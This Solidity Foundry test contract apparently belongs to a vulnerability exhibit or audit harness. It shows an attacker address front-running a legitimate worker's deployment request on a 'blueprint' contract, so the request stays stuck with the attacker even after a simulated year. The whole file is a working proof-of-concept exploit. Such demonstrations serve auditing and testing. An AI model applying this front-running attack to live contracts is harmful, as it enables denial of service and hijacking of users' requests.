// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_108_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attacker = address(0xBEEF);
        address legitWorker = address(0xCAFE);
        address user = address(0x1234);
        _attacker(attacker);

        (bytes32 p1, bytes32 req1) = _createRequest(user, bytes32(uint256(1)), "proposal1", "server1");
        (bytes32 p2, bytes32 req2) = _createRequest(user, bytes32(uint256(2)), "proposal2", "server2");

        bytes4 sel = bytes4(keccak256("submitDeploymentRequest(bytes32,bytes32)"));

        bytes memory data1 = abi.encodeWithSelector(sel, p1, req1);
        vm.prank(legitWorker);
        bool okBefore = _probe("claimDeployment", address(blueprint), data1);
        assertTrue(okBefore, "legit claim before attack failed");

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(p2, req2);

        // Long delay: no timeout should free the request.
        vm.roll(block.number + 100000);
        vm.warp(block.timestamp + 365 days);

        bytes memory data2 = abi.encodeWithSelector(sel, p2, req2);
        vm.prank(legitWorker);
        bool okAfter = _probe("claimDeployment", address(blueprint), data2);
        assertFalse(okAfter, "legit claim after attack succeeded");

        (, address worker) = blueprint.requestDeploymentStatus(req2);
        assertEq(worker, attacker, "request no longer stuck with attacker");
    }

    function _createRequest(address user, bytes32 pid, string memory prop, string memory url)
        private
        returns (bytes32, bytes32)
    {
        vm.prank(user);
        bytes32 req = blueprint.createProjectIDAndDeploymentRequest(pid, prop, url);
        return (pid, req);
    }
}
